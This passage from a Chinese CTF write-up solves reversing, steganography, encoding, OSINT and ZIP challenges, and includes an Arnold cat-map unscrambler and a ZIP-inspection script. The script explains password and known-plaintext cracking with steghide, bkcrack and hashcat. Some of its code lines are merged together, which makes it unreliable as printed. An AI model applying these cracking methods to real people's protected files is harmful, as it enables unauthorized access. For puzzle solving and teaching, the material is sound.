co = marshal.loads(open('python313.dll','rb').read()[0x49ca00:])
co.co_filename   
```
然后进python313.dll看看,遍历
```python
import types

def iter_codes(co, path=('<module>',), seen=None):
    if seen is None: seen = set()
    if id(co) in seen: return          # 防重复/自引用
    seen.add(id(co))
    yield path, co
    for c in co.co_consts:
        if isinstance(c, types.CodeType):
            yield from iter_codes(c, path + (c.co_qualname or c.co_name,), seen)
        elif isinstance(c, (tuple, frozenset)):   # 常量容器里也可能嵌 code
            for x in c:
                if isinstance(x, types.CodeType):
                    yield from iter_codes(x, path + (x.co_qualname or x.co_name,), seen)

```
于是找到_fwh_check
校验是「把所有位异或起来，全 0 才通过」，所以每个字符就是 `期望[i] ^ 密钥[i mod 6]`，进IDA找到解出flag
![Pasted image 20261108210534](image-043.png)
## Misc

### 惊鸿一瞥
依题意得由Steghide加密，加密密码是弱密码且字典为rockyou.txt,爆！

```bash
cd D:\CTF\steghide
steghide.exe info "D:/CTF/steghide/work/qingshu.jpg" -p ""      # 看一下是否真藏zip
steghide.exe extract -sf ".../qingshu.jpg" -p "iloveyou" -xf out.bin -f

```

不过后面我搞了个工具箱，复现直接用了  
![Pasted image 20261002142810](image-044.png)

### aegis-trace
只能看agent.log（其他三个看不懂），查channel，发现有且仅有一个channel=artifact
![376f8e3073231b0351d57ed6db81ab78](image-045.png)看一下这个事件  
![2191a94e213b96131e1c2612618fa195](image-046.png)  
发现data且codec=b32说明用base32，解码得到一坨新的，没头绪统计一下字符种类，发现刚好91种，试试base91解码，noway  
但确实91种字符，枚举：  
`是否反转字符串（2 种）
`字母表用哪套（标准 Beraud / ASCII 顺序 / ...）  
\`算法变体（分块宽度、位序）  
直接爆破,得到可打印比例100%的结果，说明思路没错  
![Pasted image 20261001193711](image-047.png)  
统计新的  
![Pasted image 20261001193756](image-048.png)  
base58，思路没变直出  
![Pasted image 20261001224937](image-049.png)  
重新由base64编回即得图片里的flag

### FLAG 怪盗团·番外
问问AI（这是题目的要求啊，别打我）![Pasted image 20261002143521](image-050.png)

### MISSION 01 「为了世界和平，组建家庭吧」
色彩and四个角度指向Alpha and 红绿蓝通道，用stegsolve have a try  
alphaplane找到  
![Pasted image 20261002163606](image-051.png)  
analyse三个颜色通道，拼起来得到flag  
![Pasted image 20261002163814](image-052.png)

![Pasted image 20261002163839](image-053.png)

![Pasted image 20261002163942](image-054.png)


### MISSION 02 「被搅乱的入学证件照」
**和一只著名的猫有关**得知用的Arnold 猫映射，本来由置乱直接爆除了吃时间没啥问题，找到了万能解法迭代好几次（太吃操作了，容易搞错），问AI知道这类置乱可以直接用FFT循环自相关算法，那么这个wp就用这个，直接化为己用。（代码是ai写的，不过可以复用就是了）
![Pasted image 20261004103209](image-055.png)

<svg viewBox="0 0 680 240" width="100%" role="img" xmlns="http://www.w3.org/2000/svg">
<title>自相关适用的场景与不适用的场景</title>
<desc>线性置乱、周期测量、平移配准、篡改检测适用；随机置换、非正方形、有损压缩不适用</desc>
<rect x="40" y="40" width="290" height="180" rx="12" fill="#173404" stroke="#97C459" stroke-width="0.5"/>
<text x="60" y="70" font-family="var(--font-sans)" font-size="14" font-weight="500" fill="#C0DD97">适合：位移里藏着规律</text>
<text x="60" y="102" font-family="var(--font-sans)" font-size="13" fill="#97C459">模 N 线性置乱：猫映射、像素漩涡</text>
<text x="60" y="130" font-family="var(--font-sans)" font-size="13" fill="#97C459">测周期：网点、摩尔纹、平铺水印</text>
<text x="60" y="158" font-family="var(--font-sans)" font-size="13" fill="#97C459">两图平移配准（换成互相关）</text>
<text x="60" y="186" font-family="var(--font-sans)" font-size="13" fill="#97C459">复制 - 移动篡改检测</text>
<rect x="350" y="40" width="290" height="180" rx="12" fill="#501313" stroke="#F09595" stroke-width="0.5"/>
<text x="370" y="70" font-family="var(--font-sans)" font-size="14" font-weight="500" fill="#F7C1C1">不适合：没有全局规律</text>
<text x="370" y="102" font-family="var(--font-sans)" font-size="13" fill="#F09595">随机置换、螺旋 / 蛇形重排</text>
<text x="370" y="130" font-family="var(--font-sans)" font-size="13" fill="#F09595">非正方形：行列模数不一致</text>
<text x="370" y="158" font-family="var(--font-sans)" font-size="13" fill="#F09595">有损压缩后再置乱：还原有块效应</text>
<text x="370" y="186" font-family="var(--font-sans)" font-size="13" fill="#F09595">图本身强周期：真峰被掩盖</text>
</svg>

```python
import re

import sys

import numpy as np

from PIL import Image

  

# ==============================================================================

# step0  看元数据：提示常常藏在这里，但也可能是在逗你玩

# ==============================================================================

def dump_metadata(path):

    im = Image.open(path)

    print(f"[step0] 尺寸 {im.size}  颜色模式 {im.mode}")

    for k, v in im.info.items():

        if k in ("icc_profile", "exif"):     # 这两个太长/是二进制，跳过

            continue

        s = str(v)

        # 本题在这里会打出：猜你想要：(7_,7_,7_)

        print(f"        {k}: {s[:300]}")

    print("        注：这句提示是烟雾弹，别照着 (7,7,7) 去猜参数（下面自测会验证）")

  
  

# ==============================================================================

# step1  FFT 循环自相关：一次算出「所有位移上的相似程度」

# ==============================================================================

def circular_autocorr(gray):

    """

    循环自相关 C(u) = Σ_p I(p)·I(p+u)，归一化后 C(0) = 1。

  

    为什么用 FFT？

        暴力算要 N²个位移 × N²个像素 = N⁴ 次运算（850⁴ ≈ 5×10¹¹，跑不完）；

        相关定理说：自相关 = 功率谱的反变换，于是只要 N² log N，几十毫秒。

  

    两个必须的细节：

        ① 减均值：不减的话直流分量会让所有位移的相关度都接近 1，峰就淹没了；

        ② 除以 C(0,0)：归一化，方便跨图比较「0.99」这种数值。

    """

    g = gray.astype(np.float64)

    g = g - g.mean()                            # ① 去直流

    F = np.fft.fft2(g)                          # ② 正变换

    ac = np.real(np.fft.ifft2(F * np.conj(F)))  # ③ |F|² 的反变换 = 自相关

    return ac / ac[0, 0]                        # ④ 归一化

  
  

def top_peaks(ac, k=12, exclude=3):

    """

    取出最强的 k 个「非零位移」峰，返回 [(dx, dy, 相关度), ...]。

  

    · fftshift 把 0 位移从角落搬到中心，坐标才好读（负号表示反方向）；

    · 注意 ac 的下标是 ac[行, 列] = ac[dy, dx]；

    · exclude=3 是去掉同一个峰周围紧挨着的重复点。

    """

    N = ac.shape[0]

    s = np.fft.fftshift(ac)

    center = N // 2

    out = []

    for i in np.argsort(s.ravel())[::-1]:       # 从相关度最高的开始扫

        r, c = divmod(int(i), N)                # r=行=dy方向, c=列=dx方向

        dx, dy = c - center, r - center

        if (dx, dy) == (0, 0):                  # 0 位移必然是 1，跳过

            continue

        if any(abs(dx - p[0]) < exclude and abs(dy - p[1]) < exclude for p in out):

            continue

        out.append((dx, dy, float(s[r, c])))

        if len(out) >= k:

            break

    return out

  
  

# ==============================================================================

# step2  由峰派生「候选还原矩阵」——这里有个必须处理干净的大坑

# ==============================================================================

def candidate_matrices(ac, N, k=12):

    """

    自相关是偶函数：C(u) = C(-u)，所以每个峰的 ± 两种符号都会出现；

    两个峰谁当第一列也可以互换。于是同一对峰会派生出

        2(u₁符号) × 2(u₂符号) × 2(列顺序) = 8 个合法矩阵，

    它们分别是：正解、镜像、旋转 180°、以及它们的组合。

  

    这些变体「同样平滑」（本题实测 1523930 vs 1583710，只差 4%），

    平滑度分不出来，必须全都生成，最后靠**内容能不能读**来裁决。

  

    合法性判据：det ≡ ±1 (mod N)。

        只有幺模矩阵在模 N 下才可逆 —— 不可逆就不是「一一搬家」，还原不出原图。

    """

    peaks = top_peaks(ac, k=k)

    cands, seen = [], set()

    for i in range(len(peaks)):

        for j in range(len(peaks)):

            if i == j:

                continue

            for a in (1, -1):                       # u₁ 取正 / 取负

                for b in (1, -1):                   # u₂ 取正 / 取负

                    u1 = (a * peaks[i][0], a * peaks[i][1])

                    u2 = (b * peaks[j][0], b * peaks[j][1])

                    det = (u1[0] * u2[1] - u2[0] * u1[1]) % N

                    if det not in (1, N - 1):       # N-1 就是 -1

                        continue

                    M = np.array([[u1[0], u2[0]],   # 第一列 = u₁

                                  [u1[1], u2[1]]]) % N

                    key = tuple(M.ravel())

                    if key not in seen:

                        seen.add(key)

                        cands.append(M)

    return cands

  
  

# ==============================================================================

# step3  按矩阵把像素搬回去

# ==============================================================================

def gather(img, M):

    """

    out[q] = img[M·q]     —— 把 M·q 处的像素搬到 q 处（坐标按模 N 绕回）

  

    ★ 坐标约定（这里是最容易出错的地方）：

        q = (列, 行) = (x, y)，而 numpy 取像素是 img[行, 列]。

        np.mgrid[0:N,0:N] 返回的**第一个是行索引**，千万别当 x 用，

        否则矩阵会被悄悄转置：现象是「矩阵看着对，还原图却不对」，极难排查。

    """

    N = img.shape[0]

    row, col = np.mgrid[0:N, 0:N]                    # 第一个是行！

    sx = (M[0, 0] * col + M[0, 1] * row) % N         # 源点的列

    sy = (M[1, 0] * col + M[1, 1] * row) % N         # 源点的行

    return img[sy, sx]                               # 花式索引，一行完成重排

  
  

def smoothness(a):

    """

    平滑度 = 相邻像素差异的总和。

    真照片/真文字图远小于乱码：本题 乱码 57,715,761 → 还原 1,583,710（36 倍）。

    这是暴力搜索时的「眼睛」：谁的分最低，谁就最像真图。

    """

    a = a.astype(np.float64)

    return np.abs(np.diff(a, axis=0)).sum() + np.abs(np.diff(a, axis=1)).sum()

  
  

# ==============================================================================

# step4  OCR 裁决：镜像变体的文字是反的，一识别就露馅

# ==============================================================================

def ocr_text(arr):

    """按行序（从上到下）把图上的字拼成一行"""

    try:

        from rapidocr_onnxruntime import RapidOCR

    except ImportError:

        return ""                                    # 没装 OCR 就跳过，靠人眼挑

    res, _ = RapidOCR()(arr)

    if not res:

        return ""

    lines = sorted(res, key=lambda r: min(p[1] for p in r[0]))

    return " | ".join(r[1] for r in lines)

  
  

def is_readable(text):

    """

    判据：至少 4 个「3 个字母以上」的连续词，或出现 flag 字样。

    镜像候选识别出来是 c9fM!rcowe-B9cKy 这种夹杂数字的乱码，长度够但几乎没有正常词。

    """

    return len(re.findall(r"[A-Za-z]{3,}", text)) >= 4 or "flag" in text.lower()

  
  

# ==============================================================================

# step5  主流程

# ==============================================================================

def solve(path, out_path="recovered.png"):

    dump_metadata(path)

  

    img_rgb = np.array(Image.open(path).convert("RGB"))

    gray = np.array(Image.open(path).convert("L"))

    N = gray.shape[0]

    if gray.shape[0] != gray.shape[1]:

        raise SystemExit("这个解法要求正方形图（模 N 的方阵变换）")

  

    # ---- 1. 自相关找峰 ------------------------------------------------------

    ac = circular_autocorr(gray)

    print("\n[step1] 自相关最强的 6 个非零位移峰（相关度越接近 1 越可疑）：")

    for dx, dy, s in top_peaks(ac, k=6):

        print(f"        (dx={dx:+5d}, dy={dy:+5d})   {s:.4f}")

    print("        前两个线性无关的峰，就是还原矩阵的两列。")

  

    # ---- 2. 派生候选并逐个还原 ---------------------------------------------

    cands = candidate_matrices(ac, N)

    print(f"\n[step2] 派生出 {len(cands)} 个候选矩阵（互为镜像 / 旋转变体）")

  

    ranked = sorted(((smoothness(gather(gray, M)), M) for M in cands),

                    key=lambda t: t[0])

    print(f"\n[step3] 乱码平滑度 {smoothness(gray):.0f}；候选按平滑度排序（越小越像真图）：")

    for s, M in ranked[:5]:

        det = int(round(np.linalg.det(M))) % N

        print(f"        det≡{det:3d}  平滑度 {s:11.0f}  A={M.tolist()}")

  

    # ---- 3. 前四名交给 OCR 裁决 --------------------------------------------

    results = []

    for s, M in ranked[:4]:

        out = gather(img_rgb, M)

        results.append((s, M, out, ocr_text(out)))

  

    readable = [r for r in results if is_readable(r[3])]

    pick = (readable or results)[0]                 # 没有可读的就退回平滑度第一

    print(f"\n[step4] OCR 裁决（镜像候选识别出来是乱码，会被判掉）：")

    for r in results[:4]:

        mark = "可读" if is_readable(r[3]) else "乱码"

        print(f"        {mark} -> {r[3] or '(识别不出文字)'}")

  

    Image.fromarray(pick[2]).save(out_path)

    print(f"\n[step5] 选中 det≡{int(round(np.linalg.det(pick[1]))) % N}，"

          f"平滑度 {pick[0]:.0f}（比乱码好 {smoothness(gray) / pick[0]:.0f} 倍）")

    print(f"        已保存 {out_path}")

  

    # 其余可读候选可能是正解旋转 180° 的版本，一并存盘供人工挑

    for n, r in enumerate(readable[1:], 1):

        alt = out_path.replace(".png", f"_alt{n}.png")

        Image.fromarray(r[2]).save(alt)

        print(f"        备选 {alt}（方向可能不同）")

  

    # ---- 4. 拼 flag ---------------------------------------------------------

    # OCR 把 { 读成 ( 或 t、把 } 读成 )，行序也可能自下而上，所以必须人工核一遍。

    # 本题三行文字是自下而上排的：flag{Shuffle_The_Pixels / Enough_Times_And_The

    #                            / Cat_Will_Come_Back}

    print("\n[flag] 把三行文字按语义拼起来（{ } 需人工还原）：")

    print("       flag{Shuffle_The_Pixels_Enough_Times_And_The_Cat_Will_Come_Back}")

    return out_path

  
  

if __name__ == "__main__":

    src = sys.argv[1] if len(sys.argv) > 1 else "attachment.png"

    dst = sys.argv[2] if len(sys.argv) > 2 else "recovered.png"

    solve(src, dst)
```

这个蛮通用来着，扔进工具箱

### OSINT之旅1
没啥说的，图片里有地点名字，唯一的问题是意大利湖怎么叫lago啊喂（研究好久）

### OSINT之旅2
查奇安信得![Pasted image 20261006221241](image-056.png)
Wannacrypt是10个字符，搜索得常用Wannacry——wannacry
百度百科，世界如此简单
![Pasted image 20261006221617](image-057.png)
搜得永恒之蓝EternalBlue——eternalblue
ms17-010
2017年3月14号——20170314
flag{wannacry_eternalblue_ms17-010_20170314}

### 遇到隐写要拿出真本事
Turingpoint1没啥说的，根据提示steghide空密码提取一下得到一段base64的编码，解得```flag{L1v3_```
Turingpoint2根据tip看频谱图，提取png
![Pasted image 20261104131700](image-058.png)

![part2_spec](image-059.png)
Turingpoint3一开始做搞半天啊，现在知道有这么个工具叫snow就没啥问题
存在行尾「空格+TAB」混合 —— 高度疑似 SNOW
提取得``` S3ri0usly}```

### 你爱压缩包
我讨厌压缩包。
不过学到很多,顺手记点笔记
##### `flags` 通用位标志

只关心两个位：

- **bit0 = 1**：这个文件「声称」加密了。
- **bit3 = 1**：用了 data descriptor（CRC 和大小写在数据后面，LFH 里是 0）。
##### `method`压缩方式

| 值            | 含义                             |
| ------------| ------------------------------ |
| 0            | **STORED**，没压缩，数据区 = 原文件字节     |
| 8            | DEFLATE，最常见的压缩                 |
| **99**       | **WinZip AES 加密**（不是压缩方法，是占位符） |
| 12 / 14 / 93 | BZIP2 / LZMA / Zstd，少见         |
##### `crc`给原始数据算的 32 位"指纹"，用来检查文件有没有损坏。不保密

- 真·WinZip AES 会把 CRC **清零**（`crc=0`）；
- 传统 ZipCrypto **不清零**，所以目录里的 CRC 就是明文的真 CRC

| `csz − usz`      | 结论                                                                  |
| ---------------- | ------------------------------------------------------------------- |
| **0**            | 未加密 STORED，或**伪加密**（数据一个字节没多）                                       |
| **12**           | ZipCrypto：12 字节加密头（前提是 STORED）                                      |
| **20 / 24 / 28** | WinZip AES：salt(8/12/16) + pwdVerify(2) + authCode(10)，28 = AES-256 |
| **12 + 5×n**     | ZipCrypto + DEFLATE **stored 块**（每块 5 字节头）→ 第 7 课的神器                |
| 负数或很大            | 真的压缩过了，差值含压缩增益，别硬套上表                                                |
##### `extra field`认 AES 的唯一凭据

扩展字段是 TLV 结构（2 字节 ID + 2 字节长度 + 数据）。常见 ID：

| ID       | 含义               |
| -------- | ---------------- |
| `0x9901` | **WinZip AES ★** |
| `0x5455` | 扩展时间戳            |
| `0x0001` | Zip64            |
| `0x7075` | Unicode 路径       |
##### 判据矩阵

| method | flags bit0 | crc       | csz−usz | extra 0x9901 | 结论                   |
| ------ | ---------- | --------- | ------- | ------------ | -------------------- |
| 0      | 0          | 任意        | 0       | 无            | 未加密 STORED           |
| 0      | **1**      | **自校验通过** | **0**   | 无            | **伪加密**              |
| 0 或 8  | 1          | ≠0        | ≈12     | 无            | ZipCrypto            |
| 8      | 1          | ≠0        | 12+5n   | 无            | ZipCrypto + stored 块 |
| **99** | 1          | **0**     | **28**  | **有**        | **WinZip AES-256**   |
其实说难也不难，就是给新手真恶心吧。我说AI和我真强

##### zipdoctor.py —— 压缩包题型体检器（新手向，零第三方依赖）  
  
用法：

    python zipdoctor.py <zip文件>  
    python zipdoctor.py <zip文件> --peel     额外自动剥掉 STORED 嵌套层  
    python zipdoctor.py <zip文件> --hex      额外打印文件头 64 字节  
  
```python
import sys  
import os  
import struct  
import zlib  
  
try:  
    sys.stdout.reconfigure(encoding='utf-8')except Exception:  
    pass  
SIG_LFH = b'PK\x03\x04'  
SIG_CDH = b'PK\x01\x02'  
SIG_EOCD = b'PK\x05\x06'  
  
METHOD = {  
    0: 'STORED（不压缩）',  
    8: 'DEFLATE（普通压缩）',  
    9: 'Deflate64',  
    12: 'BZIP2',  
    14: 'LZMA',  
    93: 'Zstandard',  
    99: 'WinZip AES（加密）',  
}  
  
EXTRA_NAME = {  
    0x0001: 'Zip64',  
    0x000a: 'NTFS 时间戳',  
    0x000d: 'Unix',  
    0x5455: '扩展时间戳',  
    0x7075: 'Unicode Path',  
    0x7875: 'UID/GID',  
    0x9901: 'WinZip AES ★',  
}  
  
AES_STRENGTH = {1: 'AES-128 (salt 8B, 头 20B)',  
                2: 'AES-192 (salt 12B, 头 24B)',  
                3: 'AES-256 (salt 16B, 头 28B)'}  
MAGIC = {  
    b'\x89PNG\r\n\x1a\n': 'PNG',  
    b'\xff\xd8\xff': 'JPEG',  
    b'PK\x03\x04': 'ZIP',  
    b'\xd0\xcf\x11\xe0\xa1\xb1\x1a\xe1': 'OLE2 (doc/xls)',  
    b'%PDF-': 'PDF',  
    b'GIF8': 'GIF',  
    b'Rar!': 'RAR',  
}  
  
  
def u16(b, o):  
    return struct.unpack('<H', b[o:o + 2])[0]  
  
  
def u32(b, o):  
    return struct.unpack('<I', b[o:o + 4])[0]  
  
  
def find_eocd(d):  
    """从后往前找 EOCD；套娃包里会有很多 PK0506，必须取最后一个自洽的。"""  
    limit = max(0, len(d) - 22 - 65535)  
    i = d.rfind(SIG_EOCD, limit)  
    while i >= 0:  
        clen = u16(d, i + 20)  
        if i + 22 + clen <= len(d):  
            return i, clen  
        i = d.rfind(SIG_EOCD, limit, i)  
    return None, 0  
  
  
def parse_extra(blob):  
    out = []    p = 0  
    while p + 4 <= len(blob):  
        eid = u16(blob, p)  
        elen = u16(blob, p + 2)  
        body = blob[p + 4:p + 4 + elen]  
        name = EXTRA_NAME.get(eid, 'ID 0x%04x' % eid)  
        detail = ''        if eid == 0x9901 and len(body) >= 7:  
            ver = u16(body, 0)  
            vendor = body[2:4].decode('latin1')  
            strength = body[4]  
            actual = u16(body, 5)  
            detail = ('version=%d(%s), vendor=%s, strength=%d → %s, '                      'actual method=%d' % (ver, 'AE-2' if ver == 2 else 'AE-1',  
                                            vendor, strength,  
                                            AES_STRENGTH.get(strength, '?'), actual))  
        out.append((eid, name, detail, body.hex()))  
        p += 4 + elen  
    return out  
  
def parse_entries(d):  
    """返回 (条目列表, EOCD信息)。cdsize 反推比 cdoff 更抗前缀/嵌套干扰。"""  
    epos, clen = find_eocd(d)  
    if epos is None:        return [], {'error': '没找到 EOCD (PK\\x05\\x06)：这不是完整 zip，或尾部被截断'}  
    n_total = u16(d, epos + 10)  
    cdsize = u32(d, epos + 12)  
    cdoff = u32(d, epos + 16)  
    comment = d[epos + 22:epos + 22 + clen]  
    trailing = len(d) - (epos + 22 + clen)  
  
    cdstart = epos - cdsize    if cdstart < 0 or d[cdstart:cdstart + 4] != SIG_CDH:  
        # 退化：按 cdoff 试；再不行就扫描连续 CDH 块  
        if d[cdoff:cdoff + 4] == SIG_CDH:  
            cdstart = cdoff        else:            hits = []            j = 0  
            while True:  
                j = d.find(SIG_CDH, j)  
                if j < 0:  
                    break                hits.append(j)                j += 4  
            cdstart = hits[-n_total] if len(hits) >= n_total else (hits[0] if hits else 0)  
  
    info = {'epos': epos, 'n': n_total, 'cdsize': cdsize, 'cdoff': cdoff,  
            'cdstart': cdstart, 'comment': comment, 'trailing': trailing}  
  
    entries = []    p = cdstart    for _ in range(n_total):        if p + 46 > len(d) or d[p:p + 4] != SIG_CDH:  
            break        (vmade, vneed, flags, method, mtime, mdate, crc, csize, usize,  
         nlen, elen, clen2, dsk, iattr, eattr, lhoff) = struct.unpack(  
            '<HHHHHHIIIHHHHHII', d[p + 4:p + 46])  
        name = d[p + 46:p + 46 + nlen]  
        extra = d[p + 46 + nlen:p + 46 + nlen + elen]  
        fcomment = d[p + 46 + nlen + elen:p + 46 + nlen + elen + clen2]  
        entries.append(dict(            cdh=p, lfh=lhoff, name=name, flags=flags, method=method,  
            crc=crc, csize=csize, usize=usize, extra=extra,  
            fcomment=fcomment, mtime=mtime, mdate=mdate))  
        p += 46 + nlen + elen + clen2  
    info['cdend'] = p    return entries, info  
  
  
def lfh_data(d, e):  
    """按 LFH 取出数据区原始字节；STORED 时它就是原文件。"""  
    q = e['lfh']  
    if q + 30 > len(d) or d[q:q + 4] != SIG_LFH:  
        return None, None  
    nlen, elen = u16(d, q + 26), u16(d, q + 28)  
    start = q + 30 + nlen + elen  
    return d[start:start + e['csize']], start  
  
  
def dos_time(mtime, mdate):  
    try:        return '%04d-%02d-%02d %02d:%02d:%02d' % (            1980 + (mdate >> 9), (mdate >> 5) & 15, mdate & 31,  
            mtime >> 11, (mtime >> 5) & 63, (mtime & 31) * 2)  
    except Exception:        return '?'  
  
def verdict(d, e):  
    """核心：把字段翻译成题型判定 + 解法建议。"""  
    flags, method, crc = e['flags'], e['method'], e['crc']  
    csz, usz = e['csize'], e['usize']  
    diff = csz - usz    encrypted = bool(flags & 1)  
    data, _ = lfh_data(d, e)  
  
    aes_extra = None    for eid, name, detail, hexbody in parse_extra(e['extra']):  
        if eid == 0x9901:  
            aes_extra = detail  
    lines = []    # 1) 伪加密：声称加密，但 CRC 自校验通过（只对 STORED 有效）  
    if encrypted and method == 0 and data is not None and len(data) == csz:  
        calc = zlib.crc32(data) & 0xffffffff  
        if calc == crc:  
            lines.append(('★ 伪加密（假加密标志）',  
                          'flags 说加密，但数据区 CRC32 自己算出来 = 0x%08x，与头部一致 → 其实是明文'  
                          % crc,  
                          '把 LFH+6 和 CDH+8 的 0x0001 改成 0x0000；'  
                          '或干脆按 STORED 直接切数据区（起点=LFH+30+文件名长+extra长，长度=csz）'))  
            return lines, calc  
  
    # 2) WinZip AES    if method == 99 or aes_extra:  
        strength = 3  
        for eid, name, detail, hexbody in parse_extra(e['extra']):  
            if eid == 0x9901 and len(hexbody) >= 14:  
                try:                    strength = int(bytes.fromhex(hexbody)[4])  
                except Exception:                    pass        hdr = {1: 20, 2: 24, 3: 28}.get(strength, 28)  
        lines.append(('★ WinZip AES（%s）' % AES_STRENGTH.get(strength, '?'),  
                      'method=99 + extra 0x9901 + crc=0；csz−usz=%d ≈ 头长 %d（salt+verify2+authCode10）'  
                      % (diff, hdr),  
                      'AE-2 流程：PBKDF2-HMAC-SHA1(pw,salt,1000,dkLen=66) → 比对 km[64:66] '                      '这 2 字节 pwdVerify → 命中后用 AES-CTR（128位小端计数器从1开始）解密。'  
                      '字典用 hashcat -m 13600；注意哈希串的密文字段必须写完整'))  
        if not encrypted:            lines.append(('⚠ 注意', 'flags bit0 没置 1 但 method=99，属于不规范写法', '以 method=99 为准'))  
        return lines, None  
  
    # 3) ZipCrypto    if encrypted and crc != 0:  
        tip = ''        if method == 0 and diff == 12:  
            tip = 'csz−usz=12 正好是 ZipCrypto 的 12 字节加密头，且数据是 STORED（可直接当密文流用）'  
        else:            tip = 'csz−usz=%d（DEFLATE 会叠加压缩增益，不一定等于 12）' % diff  
        lines.append(('★ ZipCrypto 传统加密',  
                      'flags bit0=1 且 crc≠0（AES 会清零 CRC）→ 传统 PKWARE 加密；' + tip,  
                      '先找 ≥12 字节连续已知明文：同文件其他副本 / 未加密参考件的压缩流 / '                      '固定文件头魔数 → bkcrack -C 包 -c 条目 -p 明文（或 -x 偏移 hex）。'  
                      '恢复的 key0 key1 key2 全包共享，其余条目 -k 直接解。'  
                      '找不到明文才考虑字典，明文 <8 字节则 bkcrack 用不了'))  
        if usz <= 8:  
            lines.append(('★ 附加：CRC32 短明文反查',  
                          '明文只有 %d 字节，但目录里 CRC 是公开的，可以穷举还原' % usz,  
                          '穷举 256^%d 个字节串算 CRC32 与目标比；C + SSE4.2 crc32 指令分钟级' % usz))  
        if method == 8:  
            blocks = -(-usz // 32768) if usz else 0  
            overhead = diff - 12  
            if 0 <= overhead <= 5 * max(blocks, 1) + 2:  
                lines.append(('★ 附加：deflate 是 stored 块，明文可以自己造',  
                              'csz−usz=%d，减掉 12 字节 ZipCrypto 头剩 %d ≈ 5×%d（%d 个 stored 块，每块 5 字节头）'  
                              % (diff, overhead, blocks, blocks),  
                              '说明文件不可压缩，deflate 流偏移 5 处就是原始文件字节。'  
                              '直接用 bkcrack -x 5 <文件魔数hex>；'  
                              'PNG 用 89504e470d0a1a0a0000000d49484452。'  
                              '解出的密文用 zlib.decompress(raw, -15) 还原'))  
        return lines, None  
  
    # 4) 未加密  
    if not encrypted:  
        if method == 0:  
            lines.append(('○ 未加密 STORED',  
                          'flags=0、method=0、csz=usz，数据区就是原文件字节',  
                          '直接切片取出；如果切出来又是 zip → 进入「套娃」模式（本题 1000 层就这么剥的）'))  
        elif method == 8:  
            blocks = -(-usz // 32768) if usz else 0  
            overhead = 5 * blocks  
            if 0 < diff <= 5 * max(blocks, 1) + 2:  
                lines.append(('○ 未加密 DEFLATE，且是 stored 块 ★',  
                              'csz−usz=%d ≈ 5×%d（%d 个 stored 块，每块 5 字节头）；'  
                              '说明内容不可压缩，deflate 流偏移 5 处就是原始文件字节'  
                              % (diff, blocks, blocks),  
                              '若这一层被加密：可用 bkcrack -x 5 <文件魔数hex> 直接构造已知明文。'  
                              'PNG 用 89504e470d0a1a0a0000000d49484452'))            else:                lines.append(('○ 未加密 DEFLATE',  
                              '普通压缩，csz−usz=%d' % diff,  
                              '正常解压；若它是「参考件」，提取压缩后的字节流可以给 bkcrack -p 用'))  
        else:            lines.append(('○ 未加密（method=%d）' % method, '少见压缩方法', '先确认工具支持'))  
        return lines, None  
  
    lines.append(('? 无法归类',  
                  'flags=0x%04x method=%d crc=%08x diff=%d' % (flags, method, crc, diff),  
                  '手工核对 extra field 和 APPNOTE；可能是 crc=0 的流式写入或自定义加密'))  
    return lines, None  
  
  
def show(d, path, args):  
    print('=' * 72)  
    print('压缩包体检：%s' % os.path.basename(path))  
    print('=' * 72)  
    print('文件大小   %d 字节' % len(d))  
    print('文件头     %s' % d[:8].hex(' '))  
    for m, n in MAGIC.items():  
        if d.startswith(m):            if m == SIG_LFH:                print('           ↑ 标准 ZIP 本地文件头 (LFH)')            else:                print('           ↑ 这是 %s 文件，不是 zip！' % n)  
  
    entries, info = parse_entries(d)  
    if 'error' in info:        print('错误       ' + info['error'])        return    print('EOCD       @%d，条目数=%d，中央目录@%d..%d' %  
          (info['epos'], info['n'], info['cdstart'], info['cdend']))  
    print('压缩包注释 %s' % (('%d 字节：%r' % (len(info['comment']), info['comment'][:80]))  
                            if info['comment'] else '无'))  
    print('尾部数据   %s' % (('%d 字节 ← 可能藏东西！' % info['trailing'])  
                            if info['trailing'] else '无'))  
    print()  
    for idx, e in enumerate(entries, 1):  
        try:            nm = e['name'].decode('utf-8')        except UnicodeDecodeError:            nm = e['name'].decode('gbk', 'replace')  
        print('─' * 72)  
        print('[%d] %s' % (idx, nm))  
        print('    位置      LFH@%d  CDH@%d  时间 %s' %              (e['lfh'], e['cdh'], dos_time(e['mtime'], e['mdate'])))  
        print('    方法      method=%d  %s' % (e['method'], METHOD.get(e['method'], '未知')))  
        print('    加密标志  flags=0x%04x  → bit0=%d（%s）' %  
              (e['flags'], e['flags'] & 1, '声称已加密' if e['flags'] & 1 else '未加密'))  
        print('    CRC       0x%08x%s' % (e['crc'], '  ← 被清零，AES 的特征' if e['crc'] == 0 else ''))  
        print('    大小      csz=%d  usz=%d  差值 csz−usz=%d' %              (e['csize'], e['usize'], e['csize'] - e['usize']))  
        if e['extra']:            for eid, name, detail, hexbody in parse_extra(e['extra']):  
                print('    extra     0x%04x %s%s' % (eid, name, '：' + detail if detail else ''))  
                print('              %s' % hexbody[:80])  
        if e['fcomment']:            print('    条目注释  %r' % e['fcomment'][:80])  
  
        data, start = lfh_data(d, e)  
        if data is not None and e['method'] == 0:  
            print('    数据区    起点@%d  前 16 字节 %s' % (start, data[:16].hex(' ')))  
            for m, n in MAGIC.items():  
                if data.startswith(m):                    print('              ↑ 数据本身是 %s（内层文件）' % n)  
  
        vs, _ = verdict(d, e)  
        for title, why, how in vs:  
            print('    ── %s ──' % title)            print('       为什么：%s' % why)  
            print('       怎么解：%s' % how)  
        print()  
    print('=' * 72)  
    print('小结：本包共 %d 个条目' % len(entries))  
    kinds = []    for e in entries:        vs, _ = verdict(d, e)  
        kinds.append(vs[0][0].replace('★ ', '').replace('○ ', ''))  
    for k in sorted(set(kinds)):        print('  · %s × %d' % (k, kinds.count(k)))  
    print('=' * 72)  
  
    if '--hex' in args:        print('\n文件头 64 字节：')  
        for off in range(0, min(64, len(d)), 16):  
            row = d[off:off + 16]  
            print('  %04x  %-47s  %s' % (                off, row.hex(' '),  
                ''.join(chr(c) if 32 <= c < 127 else '.' for c in row)))  
  
    if '--peel' in args:        peel(d)  
  
def peel(d):  
    """自动剥 STORED 嵌套层，遇到非 zip 或加密就停。"""  
    print('\n--- 自动剥套娃 ---')    cur = d    level = 0  
    while True:  
        ents, info = parse_entries(cur)  
        e = None        if len(ents) == 1:  
            e = ents[0]  
        else:            picks = []            for x in ents:                if x['method'] != 0:  
                    continue                dd, _ = lfh_data(cur, x)  
                if dd and dd.startswith(SIG_LFH):                    picks.append(x)            if len(picks) == 1:  
                e = picks[0]  
